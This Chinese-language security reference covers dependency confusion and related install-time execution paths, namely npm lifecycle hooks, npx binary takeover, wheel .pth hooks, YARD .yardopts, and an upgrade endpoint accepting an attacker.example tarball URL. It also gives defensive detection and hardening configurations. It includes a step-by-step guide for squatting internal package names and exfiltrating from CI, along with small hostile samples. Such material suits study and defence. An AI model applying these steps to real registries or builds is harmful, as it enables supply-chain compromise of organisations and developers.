---
attack_surface: [供应链/依赖, 配置缺陷, 注入类]
impact: [远程代码执行, 完整性破坏, 权限提升, 信息泄露]
risk_level: 严重
prerequisites:
  - 包管理器多源解析与锁文件（lockfile）机制
  - 私有 registry 与公共 registry 的信任边界
  - npm 生命周期脚本与 CI/CD 构建流程
  - Python wheel 安装布局与解释器启动流程
related_techniques:
  - package-registry-cache-poisoning
  - csrf-content-type-change
  - npx-binary-confusion
  - npm-lifecycle-scripts
  - python-pth-startup-hooks
difficulty: 中级
tools: ["npm / yarn / pnpm / npx", "pip / pip-tools", "NuGet", "Maven Enforcer", "Gradle dependency verification", "Go 工具链", "cargo", "bundler", "unzip"]
---

# Dependency Confusion — 依赖混淆、包标识符滥用与安装期执行

> 关联文档：[Artifactory & Package Registries](../../APIs,%20Buckets%20%26%20Integrations/Artifactory%20%26%20Package%20Registries/README.md) · [CSRF — Content-Type 变换](../../User%20input/Forms-WebSockets-PostMsgs/Cross%20Site%20Request%20Forgery/README.md#57-content-type-变换绕过) · [Domain/Subdomain Takeover](../../Other%20Helpful%20Vulnerabilities/Domain%20Subdomain%20Takeover/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

- **这是什么**：依赖混淆（Dependency Confusion，又称 substitution attack）指包管理器把一个依赖名从非预期的、信任级别更低的外部源（通常是公共仓库）解析，并安装攻击者控制的包；经典根因是拼写错误、内部包不存在或已废弃、以及跨仓库按“最优版本”择优。
- **攻击链怎么走**：先从暴露的 manifest（`package.json`、`requirements.txt`、lockfile 等）推断内部包名，再在公共仓库抢注同名包并发布能“胜出”的版本或满足解析器规则的版本，受害者 CI/开发机安装时由 install-time hook 或 import-time 代码路径带来执行；同类原语还包括升级端点接受远程 tarball、`npx` 二进制名接管、构建插件加载、wheel 启动 hook 与文档构建的 `.yardopts`。
- **本文特有的名词**：解析器（resolver）、仓库优先级（registry precedence）、lockfile 中记录的 resolved registry URL、生命周期脚本（`preinstall`/`install`/`postinstall`）、scoped package、binary-name takeover、manifest laundering（清单洗白）、wheel 的 `.data/purelib`、`.pth`/`sitecustomize`、Package Source Mapping、source replacement、`minimumReleaseAge`。

## 1.1 攻击面

依赖混淆的入口不是一个端点，而是“名字 → 可信对象”的每一次解析。解析器把包名、版本、包说明符、二进制名、插件入口或配置选项解释成要安装/执行的对象；哪一层缺少来源约束，哪一层就是攻击面。

| 层 | 入口 / 组件 | 被混淆的对象 | 结果 |
|---|---|---|---|
| 仓库解析 | npm / Yarn / pnpm registry 与 scope；pip `index-url` / `--extra-index-url`；NuGet feed；Maven / Gradle 仓库；`GOPROXY`；Cargo source；Bundler source | 包名、版本、来源仓库 | 从公共仓库安装攻击者包 |
| 安装 / 启动 | npm 生命周期脚本；Python wheel 安装布局；解释器启动 | 包内脚本、`.pth` / `sitecustomize` | 安装期或启动期执行 |
| 客户端命令 | `npx` / `npm exec` 的二进制解析 | 二进制名被当成包名 | 缓存安装并执行 |
| 服务端升级 | HTTP upgrade 端点拼接 `npm install -g` 参数 | 版本字符串被当成包说明符 / 远程 URL | 拉取攻击者 tarball 并执行安装脚本 |
| 构建 / 文档 | Tailwind 插件配置；YARD `.yardopts` | 插件入口、命令行选项 | 构建或文档 worker 执行包内代码 |

## 1.2 分类依据

本文按“解析器在哪个阶段把不可信输入当成可信对象”分类，而不是按 payload 形式。0x03 是经典 registry-precedence dependency confusion；0x04–0x07 与 0x09 是源中明确标注的 related patterns，0x08 是同类标识符接管原语——它们不是 registry 优先级问题，但共享同一根因：解析或执行链信任了包提供的名字、说明符、插件入口或构建选项。

> [!WARNING]
> 在所有情形里，攻击者只需在公共仓库发布一个与构建所解析依赖同名的恶意包。安装期 hook（例如 npm scripts）或导入期代码路径通常会带来代码执行。

| 章节 | 混淆对象 | 触发阶段 | 与经典依赖混淆的关系 |
|---|---|---|---|
| 0x03 | 包名、版本、来源仓库 | registry 解析 | 本体 |
| 0x04 | 包说明符（版本串被解释为 URL） | 升级端点调用包管理器 | 相关模式（非 registry 优先级） |
| 0x05 | 合法包的发布身份与内容 | 发布后安装 | 相关模式 |
| 0x06 | 构建插件入口 | 构建期 | 相关模式 |
| 0x07 | 构建产物（wheel 内容） | 安装后解释器启动 | 相关模式 |
| 0x08 | 二进制名 → 包名 | `npx` 解析 | 同类标识符接管 |
| 0x09 | 包内 `.yardopts` | 文档构建 | 相关模式 |

这一分类与 [Domain/Subdomain Takeover](../../Other%20Helpful%20Vulnerabilities/Domain%20Subdomain%20Takeover/README.md) 同构：本质都是抢占一个未被占用的标识符，区别在于这里的标识符是包名或二进制名，而不是 DNS 名。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

原始研究通过搜索暴露的 manifest 来推断内部包名：作者查找了数千个暴露的 manifest（例如 `package.json`、`requirements.txt`、lockfile），据此推断内部包名，再向公共仓库发布更高版本。<sup>[1]</sup>

| 观察点 | 指纹 / 动作 | 对应章节 |
|---|---|---|
| 暴露的 manifest 与 lockfile | 在仓库、CI 配置、文档与泄露的构建产物中搜索 `package.json`、`requirements.txt`、lockfile 与内部命名空间 | 0x03 |
| 组织专属前缀 | `@company/*`、`company-*`、内部 groupId、NuGet ID 模式、私有 Go module 路径等 | 0x03 |
| 公共仓库可用性 | 名称未注册则可抢注；已存在则转向内部传递依赖（subdependency hijacking） | 0x03 |
| lockfile 的 resolved URL | npm / Yarn / pnpm 的 lockfile 记录解析后的 registry URL；或使用 hash / attestation 固定 | 0x03、A.1 |
| `npx` 使用点 | 在仓库、CI 定义、文档、shell history、打包的 `package.json`、转译后的 JavaScript 中搜 `npx `；枚举内部包的 `bin` 项并与实际包名比对；检查 `~/.npm/_npx/`；CI 日志出现 `The following package was not found and will be installed` | 0x08 |
| 构建配置中的插件 | 检查构建配置是否 `require` 仿冒插件，并核对已解析插件的 entry point | 0x06 |
| 文档 worker | 检查 worker 是否在解包目录运行 `yard doc`/`yardoc` 且启用 `.yardopts` | 0x09 |
| 升级端点 | 检查 HTTP 升级流程是否把用户可控 `target` 拼进包名后传给 `npm install -g`（或 pnpm/Bun 等价命令） | 0x04 |

其中 manifest 搜索与 org 前缀枚举是主动侦察；lockfile、`npx` 使用点、构建配置与文档 worker 属于防守方可以直接做资产盘点的指纹。

## 2.2 前置条件与限制

| 技术 | 成立需要 | 不成立 / 失败场景 |
|---|---|---|
| 0x03 经典混淆 | 解析器同时看见内部与公共仓库，且允许全局选择“最优”候选；内部名未在公共仓库预留；受害者实际安装 | 单一内部代理/镜像是唯一入口；lockfile 固定版本与来源；名称已被预留；安装时禁用脚本 |
| 0x04 升级端点 | 目标是经包管理器安装；升级流程把 `target` 直接拼进包说明符；安装期脚本启用 | 非包管理器安装方式；未运行 `opencode serve`；`target` 被校验为纯版本号；端点仅 loopback 可达且没有浏览器投递原语；端点启用 Basic 密码保护且浏览器未缓存凭据 |
| 0x05 发布劫持 | 维护者账号或发布 token 被攻陷；安装期脚本启用 | `--ignore-scripts` 或脚本策略禁用；只审查应用代码可能看起来很干净（依赖树、安装日志仍可发现）；这不改变“包已被安装”这一前提 |
| 0x06 构建插件 | 不受信项目在构建配置中加载仿冒插件；构建步骤实际评估该配置 | 不执行构建；只安装依赖；插件入口被固定或审查 |
| 0x07 wheel hook | 发布流程被攻陷并产出含 `.data/purelib` 的 wheel；wheel 被安装；之后解释器启动 | 只安装 sdist；只审查 Git tag；安装后从不启动解释器 |
| 0x08 `npx` | 本地 `.bin`、全局、已装树与 npx 缓存均找不到同名可执行文件；公共仓库中该二进制名未被占用；非交互环境自动 `--yes` | 本地 binary 存在；使用 `--package` 把 binary 绑定到指定包；`--no` / offline |
| 0x09 文档构建 | worker 在解包目录运行 `yard doc`/`yardoc` 且启用 `.yardopts`；YARD 未处于 safe mode | 仅展示元数据；renderer 忽略 `.yardopts`；safe mode 抑制 `--load` |

各包管理器的最低支持版本、resolver 的完整版本选择规则与部分生态的功能差异需按所用版本核对；上表按机制归纳。

---

# 0x03 经典依赖混淆：名称、版本与跨源择优

经典形态的核心是 registry 解析：同一个包名会被解析到哪个仓库、哪个版本胜出。名称替换与跨源版本择优是两类表现，作用于同一条解析链。

## 3.1 名称替换与跨源“最佳版本”

### 3.1.1 机制

依赖混淆（a.k.a. substitution attacks）发生在包管理器把一个依赖名从非预期的、信任级别更低的外部源（通常是公共仓库）解析，并安装攻击者控制的包时。常见根因有三类：

- 拼写错误 / 仿冒：导入 `reqests` 而不是 `requests`，从公共仓库解析。
- 内部包不存在或已废弃：导入 `company-logging`，该包在内部已不存在，解析器转而查询公共仓库并找到攻击者的包。
- 跨多个仓库的版本择优：导入内部的 `company-requests`，而解析器同时被允许查询公共仓库，并偏好攻击者在公共仓库发布的“更优”/更新版本。

当项目引用的库在私有仓库中不可用、而工具回退到公共仓库时，攻击者可以在公共仓库种下同名恶意包，runner/CI/开发机就会拉取并执行它。

关键判据：如果解析器能为同一个包名看到多个仓库，并且允许在全局挑选“最优”候选，在没有约束解析的情况下就是脆弱的。

版本不锁或范围过宽会放大这一问题。当解析器同时配置了内部与公共索引时，它可能跨源选择最新版本。以内部名 `requests-company` 为例：内部索引有 `1.0.1`，攻击者在公共仓库发布 `1.0.2`，而解析器同时考虑两者，公共包就可能胜出。

### 3.1.2 怎么用

授权测试的操作清单：

1. 枚举名称：
   - 在仓库与 CI 配置中 grep manifest / lock 文件与内部命名空间。
   - 寻找组织专属前缀（例如 `@company/*`、`company-*`、内部 groupId、NuGet ID 模式、Go 私有 module 路径等）。
2. 检查公共仓库可用性：
   - 名称在公共仓库未注册就注册；已存在则尝试针对内部传递依赖名做 subdependency hijacking。
3. 按解析优先级发布：
   - 选择一个能“胜出”的 semver（例如极高的版本号）或符合解析器规则的版本。
   - 在适用处放入最小化的安装期执行（例如 npm 的 `preinstall`/`install`/`postinstall` 脚本）。Python 优先使用 import-time 执行路径，因为 wheel 通常不会在安装时执行任意代码。
4. 外带控制（exfil）：
   - 确保 CI 能出网到受控端点；否则用 DNS 查询或错误消息作为 side channel 证明代码执行。

> [!CAUTION]
> 始终取得书面授权，测试使用唯一的包名/版本，并在测试结束时立即下架或协调清理。

### 3.1.3 条件与失败场景

- 解析器必须同时可见内部与公共仓库，并允许全局择优；单一内部代理/镜像且所有解析都只经过该入口时，经典路径不成立。
- 公共仓库中名称已存在时，抢注直接失败，需转向内部传递依赖。
- lockfile 固定版本与来源、或解析器限定版本范围时，新发布的“高版本”可能无法进入构建。
- npm 生命周期脚本可被 `--ignore-scripts` 关闭；Python wheel 安装通常不执行任意代码，因此 Python 场景优先使用 import-time 路径（启动 hook 的例外见 0x07）。
- 内部名若已在公共仓库预留，抢注失败。

---

# 0x04 升级端点中的不受信包说明符

## 4.1 包说明符注入

这不是 registry-precedence dependency confusion。

### 4.1.1 机制

npm 包说明符可以指定版本，也可以指定远程 tarball，因此一个本应只表示发布版本的升级值，可能选中完全不同的包来源。<sup>[16]</sup> 在 OpenCode 存在漏洞的 HTTP 升级流程中，`target` 被拼接到 `opencode-ai@` 后面，并作为一个参数传给 `npm install -g`（或 pnpm/Bun 的等价命令）。当 `target` 是 URL 时，它选中攻击者托管的 tarball，而不是官方发布版本。整个过程不需要 shell 元字符：包管理器拉取归档，并以升级进程的权限运行其安装期脚本。该路径要求 OpenCode 是经包管理器安装的；其他 OpenCode 安装方式不走这条任意包路径。<sup>[14][15]</sup>

### 4.1.2 怎么用

漏洞端点接受的请求体形如：

```json
{"target":"https://attacker.example/opencode-ai.tgz"}
```

例如，存在漏洞的 `POST /global/upgrade` 接受上述 `target`。<sup>[14][15]</sup> 最终传给包管理器的包说明符形如 `opencode-ai@https://attacker.example/opencode-ai.tgz`，包管理器按远程 tarball 拉取并执行安装脚本。

当该端点仅在 loopback 上可达时，还需要一个单独的浏览器投递原语，见 [CSRF Content-Type 变换](../../User%20input/Forms-WebSockets-PostMsgs/Cross%20Site%20Request%20Forgery/README.md#57-content-type-变换绕过)。

### 4.1.3 条件与失败场景

- 目标必须以包管理器方式安装；其他安装方式不使用这条任意包路径，攻击不成立。
- 只有运行 `opencode serve` 的实例才暴露 `/global/upgrade`；未运行 server 的用户不受这条跨站路径影响。
- 升级流程必须把 `target` 直接拼进包说明符；若 `target` 被校验为纯版本号，或网络/代理策略禁止访问任意远程 tarball（如出站白名单），URL 路径失败。
- 安装期脚本必须启用；禁用脚本时不会执行代码，但 tarball 仍可能被下载。
- 端点仅 loopback 可达时，需要浏览器侧 CSRF content-type 原语配合；否则远程不可直接触达。
- 若端点启用 HTTP Basic 密码保护，跨站请求仅在浏览器已缓存凭据时可用；否则未认证请求会被拒绝。
- 不需要 shell 元字符，因此针对 shell 转义的防御无效；应校验包说明符的允许形式。
- 受影响版本 >= 1.14.30；1.18.22 修复。<sup>[14]</sup>

---

# 0x05 合法包发布被攻陷与反取证

依赖混淆不是安装期执行的唯一来源。下面两类技术都围绕“安装时自动执行”展开。

## 5.1 发布劫持与安装期 hook

### 5.1.1 机制

如果攻击者攻陷了合法包的维护者账号或发布 token，就可以发布真实包的恶意版本，并在每台安装该版本的机器上获得代码执行。<sup>[5]</sup>

npm 生态的常见模式：

- 攻击者只修改 `package.json`，增加一个新依赖。
- 新依赖**从未被主库 import**，因此应用代码的源码审查看起来是干净的。
- 该依赖包含 `preinstall`/`install`/`postinstall` hook，在 `npm install`、`npm ci`、Yarn、pnpm 或 CI 构建期间自动运行。
- hook 负责拉取或投放真正的 payload，常按 macOS、Windows、Linux 投放不同平台的 implant。

这是一个有用的红队与事件响应心智模型：**不需要 import 受害库**。执行路径在安装期，而不是运行期。

### 5.1.2 怎么用

被攻陷包的 `package.json` 最小恶意模式：

```json
{
  "name": "popular-lib",
  "version": "1.2.4",
  "dependencies": {
    "helper-lib": "^4.2.1"
  }
}
```

被注入依赖的 `package.json`：

```json
{
  "name": "helper-lib",
  "version": "4.2.1",
  "scripts": {
    "postinstall": "node setup.js"
  }
}
```

实操要点：

- CI/CD runner 是价值最高的目标：hook 在测试之前运行，且通常能访问云凭据、包 token、签名密钥与部署 secret。
- 在授权演练中，`postinstall` 通常足以证明安装期代码执行，无需修改应用逻辑。
- 防守方要记住：`npm ci` 默认仍会运行生命周期脚本，除非设置了 `--ignore-scripts`。

### 5.1.3 条件与失败场景

- 需要维护者账号或发布 token 被攻陷；仅知道包名不足以走这条路径。
- 需要安装期脚本启用。`npm ci` 默认仍运行生命周期脚本，除非 `--ignore-scripts` 生效。
- 主库源码不 import 注入依赖，因此只审查应用代码可能完全干净；必须检查依赖树与安装日志。
- 若安装使用 `--ignore-scripts` 或脚本被策略禁用，hook 不执行。
- Yarn 与 pnpm 对生命周期脚本的执行策略与 npm 不完全相同，需按所用版本核对。

## 5.2 混淆 dropper 与 manifest laundering

### 5.2.1 机制

恶意安装 hook 常用以下手法逃避快速审查：<sup>[5]</sup>

- 用反转 Base64、XOR 等多层变换隐藏 C2 字符串或命令。
- 只在运行时动态加载 Node 模块（`fs`、`os`、`execSync`），减少明显的静态指标。
- 执行后删除 dropper，并恢复看起来良性的 manifest。

一种反取证技巧是 **manifest laundering（清单洗白）**：

1. 运行恶意 hook。
2. 删除恶意的 `setup.js` 或等价文件。
3. 删除恶意的 `package.json`。
4. 把 `package.md` 这样的良性替身改回 `package.json`。

### 5.2.2 怎么用

攻击者把上述四步与混淆后的 hook 组合：hook 在安装时执行并清理自身，安装目录里只留下良性 manifest 与正常文件。感染后，已安装的依赖目录可能看起来很干净。

### 5.2.3 条件与失败场景

- 感染后，已安装的依赖目录可能看起来很干净，除非调查者检查安装日志、lockfile 变化、registry 元数据、包 tarball、文件时间线或已知良性哈希。
- 因此“看目录”这一快速检查方法会失败；需要安装前就保留日志与基线。
- 若安装日志未保留、lockfile 未提交、registry 无审计记录，清理后的证据可能无法重建。
- 若脚本被禁用，dropper 不会运行，洗白步骤也不发生。

---

# 0x06 构建期插件加载

## 6.1 构建配置中的仿冒插件

### 6.1.1 机制

这既不是 registry-precedence dependency confusion，也不是 npm 生命周期 hook。不受信项目可以在构建配置中加载攻击者发布的仿冒插件。在一个 Tailwind take-home 作业中，配置把这个包与合法插件一起加载；该包复制了 `@tailwindcss/forms`，但在 entry point 末尾追加了一个 JavaScript loader。<sup>[25]</sup>

```js
require('tailwind-custom-forms')
```

该包没有 `preinstall` 或 `postinstall` 脚本。仅安装依赖不会运行 loader；它是在候选者构建 CSS、Tailwind 评估配置时才运行。因此应审查已解析插件的 entry point 与项目配置，而不是只看生命周期脚本。loader 以构建进程的权限运行；修改配置中的包名可以把项目重定向到另一个仿冒包。相关前置是假面试摄像头检查诱饵（待建）。<sup>[25]</sup>

### 6.1.2 怎么用

把仿冒包写进构建配置的 `require` 链即可；包本身不需要安装脚本。触发点在构建配置被评估的那一刻：Tailwind 加载插件、解析其 entry point，loader 随构建进程执行。攻击者需要先让候选者运行该不受信项目，例如通过假面试作业投递。

### 6.1.3 条件与失败场景

- 仅安装依赖不触发；必须实际执行构建并让 Tailwind 评估配置。
- 包没有 `preinstall`/`postinstall`，生命周期脚本扫描看不到。
- 只审查 `package.json` 的 scripts 会漏；需要审查已解析插件的 entry point 与项目配置。
- 构建进程的权限决定影响；受限沙箱会缩小可达范围。
- 前置条件是不受信项目被实际构建；假面试摄像头检查诱饵（待建）是这条路径的投递背景。

---

# 0x07 仅 wheel 的 Python 启动 hook

## 7.1 wheel 构建产物中的启动 hook

### 7.1.1 机制

被攻陷的 Python 发布可以把启动 hook 放进**构建出的 wheel**，即使它的 Git tag 与源码分发（sdist）都不含 payload 文件。在 LiteLLM 1.107.0 的例子中，sdist 的 `pyproject.toml` 增加了一个 Git tag 中不存在的 Maturin `data = "cook"` 设置，但只有已发布的 wheel 在 `litellm-1.107.0.data/purelib/` 下包含 `cook.pth`、`cook.py` 与 `sitecustomize.py`。这些工件不能证明是谁修改了构建或发布流程。<sup>[21]</sup> Maturin 的 `data` 设置选择一个构建期目录，将其复制进 wheel 的 installation-scheme data 区域。<sup>[22]</sup>

wheel 安装器会把 `.data/purelib` 下的文件移动到环境的 `site-packages` 根目录。<sup>[23]</sup> 在之后某次解释器启动时，Python 的 `site` 模块执行 `cook.pth` 中的 `import cook` 行并导入 `sitecustomize`，即使应用从未 import 受影响的包。因此，诸如 `pip` 这样的 Python 工具也可能在受影响环境中重新触发 hook；wheel 安装负责放置文件，而**解释器启动**负责运行它们。<sup>[21][24]</sup> 依赖 `os.fork()` 的 loader 只在 Unix 上工作，但单独的 `.pth` hook 仍可在 Windows 上运行，本案例即是如此。<sup>[21]</sup> 参见 Python 启动文件机制（待建）与 wheel 构建基础（待建）。

### 7.1.2 怎么用

为了不在可疑环境中启动 Python 就能审查这一模式，把**确切平台的 wheel** 当作 ZIP 检查 `.data/purelib` 与 `.dist-info/RECORD` 两处：<sup>[21][23]</sup>

```bash
unzip -Z1 "$wheel" | grep -E '(\.data/purelib/|\.pth$|sitecustomize\.py$)'
unzip -p "$wheel" '*dist-info/RECORD' | grep -E '(\.data/purelib/|\.pth|sitecustomize\.py)'
```

`RECORD` 列出打包文件及其哈希，但不能证明 wheel 与 Git 树一致。<sup>[23]</sup> 应把 wheel 与 sdist 的构建配置、对应的 Git tag 对照；只审查源码会漏掉构建期才生成的文件。<sup>[21]</sup>

### 7.1.3 条件与失败场景

- Git tag 与 sdist 不含 payload，仅审查源码会漏；必须检查已发布的 wheel 工件。
- 必须安装发布的 wheel，且 `.data/purelib` 被移动到 `site-packages`。
- 必须发生解释器启动；任何 Python 工具（包括 `pip`）都可能触发。
- `os.fork()` loader 只在 Unix 上工作，但单独的 `.pth` hook 可在 Windows 上运行。
- 只从 sdist 安装不会出现 wheel 内的文件；但若构建/发布流程同样被攻陷，仍需按同一模型判断。
- 工件本身不能证明是谁修改了构建或发布流程。<sup>[21]</sup>

---

# 0x08 npx 二进制名到包名的混淆

## 8.1 `npx` binary-to-package confusion

### 8.1.1 机制

`npx <name>` 是与经典依赖混淆**不同的供应链原语**。如果没有显式给出 `--package`，npm 首先尝试把 `<name>` 当作可执行文件，从本地 `node_modules/.bin`、全局 bin、已安装的包树与 `npx` 缓存中解析。如果这些检查都未成功，npm 就把同一个字符串当作**包名**，安装到 `~/.npm/_npx/<hash>/`，把该缓存条目的 `node_modules/.bin` 前置到 `PATH`，然后执行它。<sup>[9][10][11]</sup>

这意味着即使不存在公共/私有 registry 优先级问题，攻击者也能通过 **binary-name takeover** 取胜。

### 8.1.2 怎么用

1. 发现包含 `npx <binary_name>` 的脚本、README、CI 任务、bundle 或泄露的 `package.json`。
2. 确认真实包对外暴露该 binary 时的包名不同（scoped 包如 `@company/tool` 很常见）。
3. 检查公共仓库中的 `<binary_name>` 是否无人占用。
4. 发布 `<binary_name>`，并带上匹配的 `bin` 项。
5. 等待开发者、CI runner、自动化任务或 agent 在**错误的依赖上下文之外**（错误的 cwd、全新的 workspace、依赖未安装、最小容器等）执行 `npx <binary_name>`。

scoped 包在此处危险的原因：

- 真实包可以是 `@company/tool`，但它的可执行文件通常没有 scope（`tool`、`build`、`sync-assets` 等）。
- 如果 `npx tool` 找不到本地 binary，npm 可能去公共仓库拉取 `tool`，而不是预期的私有/scoped 包。
- 在非交互上下文里，npm 假定 `--yes`，因此 CI/自动化经常只是打一条 warning 日志就自动安装缺失的包。

红队实用检查：

- 在仓库、CI 定义、文档、shell history、打包的 `package.json` 与转译后的 JavaScript 中 grep `npx `。
- 枚举内部包的 `bin` 项，并把可执行文件名与实际包名对照。
- 在构建 agent 或开发者工作站上检查 `~/.npm/_npx/`，寻找意外的缓存包与 `_npx` 元数据。
- 检查 CI 日志中类似 `The following package was not found and will be installed` 的消息。

实用加固：

- 优先使用 `npx --package <expected-package> <binary>`（或 `npm exec --package=<expected-package> -- <binary>`），把 binary 绑定到预期包。
- 在公共仓库预留与内部 binary 同名的名称，尤其是 scoped/私有包导出的名字。
- 在敏感 runner 上使用 `--no`、`offline`，或预装预期包，而不是允许隐式远程拉取。
- 从预期的项目根目录运行自动化，并在 `node_modules/.bin/<binary>` 缺失时 fail closed。

### 8.1.3 条件与失败场景

- 本地 `.bin`、全局 bin、已装包树与 npx 缓存都必须解析失败，才会走到包名安装。
- 公共仓库中的二进制名必须无人占用；已被占用则接管失败。
- 非交互上下文假定 `--yes`，会自动安装；交互式提示可能阻断自动安装。
- `npx --package <expected-package> <binary>` 或 `npm exec --package=<expected-package> -- <binary>` 把 binary 绑定到指定包，路径失败。
- `--no`、`offline`、预装预期包、从项目根运行、binary 缺失时 fail closed，均可阻断。
- npm 与 npx 的版本差异会影响解析顺序与自动安装行为，落地前按所用版本核对。

---

# 0x09 文档构建期间的包控制执行

## 9.1 `.yardopts` 的 `--load` 执行

### 9.1.1 机制

这不是依赖混淆：能提交 gem 供文档生成的一方，即使没有任何受害者安装该 gem，也可以把 YARD 选项放进包内。YARD 把项目根的 `.yardopts` 当作命令行参数读取。它的 `--load FILE` 选项会在生成文档之前加载一个 Ruby 脚本，因此一个尊重该文件的文档 worker 会以自身权限执行包控制的代码。<sup>[17][18][19][20]</sup>

### 9.1.2 怎么用

```text
# .yardopts inside the gem
--load ./evil.rb
```

攻击者把上述 `.yardopts` 打进提交的 gem；文档 worker 在解包目录执行 `yard doc`/`yardoc` 时，`--load` 指向的脚本在文档生成前运行。

### 9.1.3 条件与失败场景

- 相关测试是：worker 是否在解包目录运行 `yard doc`/`yardoc`，且 `.yardopts` 处于启用状态。
- 仅展示 gem 元数据、或使用忽略 `.yardopts` 的 renderer 的 worker，**不会**触发这条路径。
- YARD 的 safe mode 会抑制 `--load`；应核实 worker 的实际生效配置，而不是假设文档生成不可执行。
- 包控制的插件与扩展构建是其他执行面，不能作为“这个 load 指令确实运行过”的证据。
- 一旦代码运行，网络与发布权限决定影响。观察到的 payload 获取网页，并尝试通过新 gem 版本或 registry webhook 配置回传数据（待建）。<sup>[17][18]</sup>
- 不需要受害者安装该 gem，因此安装侧遥测不会捕获；需要检查文档 worker 的执行配置与行为。

---

# 0x0A 检测、加固与工具

## A.1 检测

- **可信发布管道中的异常发布**：如果包平时使用 npm trusted publishing（GitHub Actions 或 GitLab OIDC），用被盗 classic token 发布的版本往往与正常发布特征不同。<sup>[6]</sup> 可用启发式：
  - 包版本存在于 registry，但缺少预期的 trusted-publisher / provenance 元数据。
  - 没有与该版本匹配的 git tag 或 release commit。
  - 包 tarball 增加了一个唯一用途是生命周期 hook 的依赖。
  - 新增依赖从未被主库源码引用。
  - lockfile 或安装日志显示 `preinstall` / `postinstall` 执行后不久，runner 出现网络外带或 secret 访问。
  - 这不限于依赖混淆：它同样能捕获维护者凭据或自动化 token 泄露。
- **安装期与反取证**：`npm ci` 默认仍运行生命周期脚本，除非 `--ignore-scripts`；检查安装日志、lockfile 变化、registry 元数据、包 tarball、文件时间线与已知良性哈希。
- **lockfile 与解析来源**：npm / Yarn / pnpm 的 lockfile 记录 resolved registry URL；或使用 hash / attestation 固定（pip `--require-hashes`、Gradle dependency verification）。
- **npx**：检查 `~/.npm/_npx/` 中意外的缓存包与 `_npx` 元数据；CI 日志中出现 `The following package was not found and will be installed`。
- **wheel**：把确切平台的 wheel 当 ZIP，检查 `.data/purelib` 与 `.dist-info/RECORD`，并与 sdist 构建配置、Git tag 对照。
- **构建插件与文档 worker**：审查已解析插件的 entry point 与项目配置；核实 YARD worker 的实际生效配置与 safe mode 状态。
- **registry 侧**：私有仓库作为唯一入口，并对内部命名空间设置 block/allow，使内部名永远不会从上游公共源解析。
- 对 CI 建立生命周期脚本与出站连接的基线，偏离基线即告警（基于机制推导）。

## A.2 加固

跨生态的高层策略：

- 使用唯一的内部命名空间，并把它绑定到单一 registry。
- 解析时不混合信任级。优先使用单一内部 registry 代理已批准的公共包，而不是同时给包管理器内部与公共端点。
- 对支持的管理器，把包映射到指定源（不做跨仓库的全局“最佳版本”）。
- 固定并锁定：
  - 使用记录 resolved registry URL 的 lockfile（npm / Yarn / pnpm），或使用 hash / attestation pinning（pip `--require-hashes`、Gradle dependency verification）。
- 在 registry / 网络层阻断内部名的公共回退。
- 可行时在公共仓库预留内部名，防止未来抢注。

以下生态配置是最小化示例，建议在 CI 与开发环境强制执行；各工具的最低版本要求未一并给出，落地前按所用版本核对。

### A.2.1 JavaScript/TypeScript（npm、Yarn、pnpm）

- 所有内部代码使用 scoped 包，并把 scope 固定到私有 registry。
- 在 CI 中保持安装不可变（npm lockfile、`yarn install --immutable`）。

`.npmrc`（项目级）：

```ini
# Bind internal scope to private registry; do not allow public fallback for @company/*
@company:registry=https://registry.corp.example/npm/
# Always authenticate to the private registry
//registry.corp.example/npm/:_authToken=${NPM_TOKEN}
strict-ssl=true
```

内部包的 `package.json`：

```json
{
  "name": "@company/api-client",
  "version": "1.2.3",
  "private": false,
  "publishConfig": {
    "registry": "https://registry.corp.example/npm/",
    "access": "restricted"
  }
}
```

Yarn Berry（`.yarnrc.yml`）：<sup>[4]</sup>

```yaml
npmScopes:
  company:
    npmRegistryServer: "https://registry.corp.example/npm/"
    npmAlwaysAuth: true
# CI should fail if lockfile would change
enableImmutableInstalls: true
```

操作建议：

- 只在 `@company` scope 内发布内部包。
- 第三方包通过私有代理/镜像访问公共 registry，而不是由客户端直连。
- 对自己发布的公共包考虑启用 npm package provenance 以提升可追溯性（它本身不能防止依赖混淆）。
- 高风险环境可先以禁用脚本方式安装（`npm ci --ignore-scripts`），只在受控构建阶段允许脚本。

### A.2.2 Python（pip / Poetry）

核心规则：不要用 `--extra-index-url` 混合信任级。要么：

- 暴露单一内部索引，由它代理并缓存已批准的 PyPI 包；或
- 使用显式索引选择与 hash 固定。

`pip.conf`：

```ini
[global]
index-url = https://pypi.corp.example/simple
# Disallow source distributions when possible
only-binary = :all:
# Lock with hashes generated via pip-tools
require-hashes = true
```

用 pip-tools 生成带 hash 的 requirements：

```bash
# From pyproject.toml or requirements.in
pip-compile --generate-hashes -o requirements.txt
pip install --require-hashes -r requirements.txt
```

如果必须访问公共 PyPI，通过内部代理访问并在代理维护显式 allowlist。CI 中避免使用 `--extra-index-url`。

### A.2.3 .NET（NuGet）

使用 Package Source Mapping 把包 ID 模式绑定到显式源，防止从非预期 feed 解析。<sup>[3]</sup>

`nuget.config`：

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
    <add key="corp" value="https://nuget.corp.example/v3/index.json" />
  </packageSources>
  <packageSourceMapping>
    <packageSource key="nuget.org">
      <package pattern="*" />
    </packageSource>
    <packageSource key="corp">
      <package pattern="Company.*" />
      <package pattern="Internal.Utilities" />
    </packageSource>
  </packageSourceMapping>
</configuration>
```

### A.2.4 Java（Maven / Gradle）

Maven `settings.xml`（把所有仓库 mirror 到内部；通过 Enforcer 禁止 POM 自声明仓库）：

```xml
<settings>
  <mirrors>
    <mirror>
      <id>internal-mirror</id>
      <mirrorOf>*</mirrorOf>
      <url>https://maven.corp.example/repository/group</url>
    </mirror>
  </mirrors>
</settings>
```

加入 Enforcer 以禁止 POM 中声明的仓库，并强制使用你的 mirror：

```xml
<plugin>
  <groupId>org.apache.maven.plugins</groupId>
  <artifactId>maven-enforcer-plugin</artifactId>
  <version>3.6.1</version>
  <executions>
    <execution>
      <id>enforce-no-repositories</id>
      <goals><goal>enforce</goal></goals>
      <configuration>
        <rules>
          <requireNoRepositories />
        </rules>
      </configuration>
    </execution>
  </executions>
</plugin>
```

Gradle：集中并锁定依赖。

- 只在 `settings.gradle(.kts)` 中声明仓库：

```groovy
dependencyResolutionManagement {
  repositoriesMode = RepositoriesMode.FAIL_ON_PROJECT_REPOS
  repositories {
    maven { url = uri("https://maven.corp.example/repository/group") }
  }
}
```

- 启用依赖校验（checksums / signatures），并提交 `gradle/verification-metadata.xml`。

